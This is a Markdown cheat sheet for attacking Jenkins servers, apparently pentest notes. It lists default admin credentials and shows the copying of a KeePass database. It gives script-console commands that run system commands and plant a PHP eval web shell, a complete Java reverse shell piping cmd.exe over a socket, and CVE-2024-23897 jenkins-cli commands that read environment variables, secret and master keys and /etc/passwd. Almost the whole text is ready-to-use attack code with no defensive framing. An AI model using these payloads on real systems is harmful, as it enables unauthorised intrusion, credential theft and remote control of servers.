# Common Credentials
```
admin:admin
```
### File Transfer
```
PS C:\Users\Administrator\.jenkins\workspace\0xdf> copy \users\kohsuke\Documents\CEH.kdbx .
PS C:\Users\Administrator\.jenkins\workspace\0xdf> ls


    Directory: C:\Users\Administrator\.jenkins\workspace\0xdf


Mode                LastWriteTime         Length Name                                                                  
----                -------------         ------ ----                                                                  
-a----        9/18/2017   1:43 PM           2846 CEH.kdbx  
```
![image](https://github.com/user-attachments/assets/314590f5-7dcb-4f7d-bd2b-10914578d8f3)
# Command Execution
https://juejin.cn/post/7024025078396370975
```
Leveraging script console:http://jenkins.inlanefreight.local:8000/script

println "whoami".execute().text
println "ifconfig".execute().text
new File("D:\\phpstudy_pro\\WWW\\php_shell.php").write('<?php @eval($_POST[cmd]);?>');
```
java reverse shell
```
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```
### CVE-2024-23897
Download jenkins-cli.jar: jenkins-url/jnlpJars/jenkins-cli.jar
```
JENKINS_HOME=/var/jenkins_home
java -jar jenkins-cli.jar -s http://172.16.1.19:8080/ -http help 1 "@/proc/self/environ"    //看文件目标路径
java -jar jenkins-cli.jar -s http://172.16.1.19:8080/ -http help 1 "@/var/jenkins_home/secret.key"  //读取密钥
java -jar jenkins-cli.jar -s http://172.16.1.19:8080/ -http help 1 "@/var/jenkins_home/secrets/master.key"  //查看加密内容
java -jar jenkins-cli.jar -s http://172.16.1.19:8080/ -http connect-node "@/etc/passwd"
```
### CVE-2018-1999002 and CVE-2019-1003000 
pre-authenticated remote code execution worked on Jenkins version 2.137
